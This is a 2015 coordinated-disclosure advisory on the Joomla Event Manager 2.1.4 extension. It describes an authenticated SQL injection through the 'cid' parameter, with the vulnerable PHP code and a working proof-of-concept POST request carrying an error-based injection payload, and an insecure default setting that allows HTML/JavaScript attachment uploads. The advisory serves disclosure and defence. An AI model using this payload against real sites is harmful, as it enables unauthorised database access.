---
title: "Joomla Event Manager (JEM) 2.1.4: SQL injection and insecure file upload"
description: "An authenticated SQL injection and an insecure default upload setting in the JEM 2.1.4 extension for Joomla."
date: 2015-08-12
vendor: JEM project
product: Joomla Event Manager (JEM) extension for Joomla
affected: "2.1.4"
fixed: "Fixed in the development branch on 2015-08-12"
vuln_type: SQL injection (CWE-89), insecure file upload (CWE-434)
disclosure: Coordinated
---

*Originally published on [GitHub](https://github.com/martinosani/vr/tree/master/security-advisories/web/joomla/jem-2.1.4-multiple) and [Exploit-DB](https://www.exploit-db.com/exploits/37767).*

I identified several vulnerabilities and insecure settings in the Joomla Event Manager extension,
JEM 2.1.4. A malicious user could use them to access back-end database data and to attack
application clients. The attacker must have valid credentials to exploit these issues.

## SQL injection

An authenticated user can execute arbitrary SQL queries through an SQL injection in the
functionality that publishes and unpublishes events. The vulnerable resource is
`index.php?option=com_jem&view=myevents` and the injection point is the `cid` parameter.

### Source code

```php
// sites/models/myevents.php
function publish($cid = array(), $publish = 1)
{
    if (is_array($cid) && count($cid)) {
       $cids = implode(',', $cid);

       $query = 'UPDATE #__jem_events'
         . ' SET published = '. (int) $publish
         . ' WHERE id IN ('. $cids .')'
         . ' AND (checked_out = 0 OR (checked_out = ' .$userid. '))';

       $this->_db->setQuery($query);
   }
}
```

### Proof of concept

```http
POST /joomla3.4.3/index.php?option=com_jem&view=myevents&Itemid=151 HTTP/1.1
Host: 127.0.0.1
User-Agent: Mozilla/5.0
Cookie: 55cfbe406ffe44b0159d9a943820d207=gauuoq0rqlakkltqj4dd1mpd76; jpanesliders_stat-pane=0; jpanesliders_event-sliders-10=2; d6300469df4ad94ccc019d02bc74f647=4339lu3g2tn4lhg2lvgd8ft263
Connection: keep-alive
Content-Type: application/x-www-form-urlencoded
Content-Length: 352

filter=1&filter_search=&limit=10&cid%5B%5D=1,2)%20AND%20(SELECT%206959%20FROM(SELECT%20COUNT(*),CONCAT(VERSION(),FLOOR(RAND(0)*2))x%20FROM%20INFORMATION_SCHEMA.TABLES%20GROUP%20BY%20x)a)%20AND%20(1577=1577&filter_order=a.dates&filter_order_Dir=&enableemailaddress=0&boxchecked=1&task=myevents.unpublish&option=com_jem&5c597c6e06b1d6627024f147b562ecaf=1
```

## Insecure file upload

With its default settings, JEM allows HTML/HTM files to be uploaded as event attachments. An
authenticated attacker could upload HTML files containing malicious code (e.g. JavaScript). These
attachments are reachable at `<website>/media/com_jem/attachments/event/event[id]/`, or can be
downloaded and opened locally in the victim's browser.

Attachments are handled by `/site/classes/attachments.class.php`. The file types allowed by
default are defined in `/admin/sql/install.mysql.utf.sql`.

## Disclosure timeline

| Date       | Event                                              |
|------------|----------------------------------------------------|
| 2015-08-01 | Vendor notified                                    |
| 2015-08-12 | Vendor fixes the issues in the development branch  |

## References

- [Original advisory on GitHub](https://github.com/martinosani/vr/tree/master/security-advisories/web/joomla/jem-2.1.4-multiple)
- [Exploit-DB 37767](https://www.exploit-db.com/exploits/37767)
- [Joomla Event Manager](https://www.joomlaeventmanager.net/)
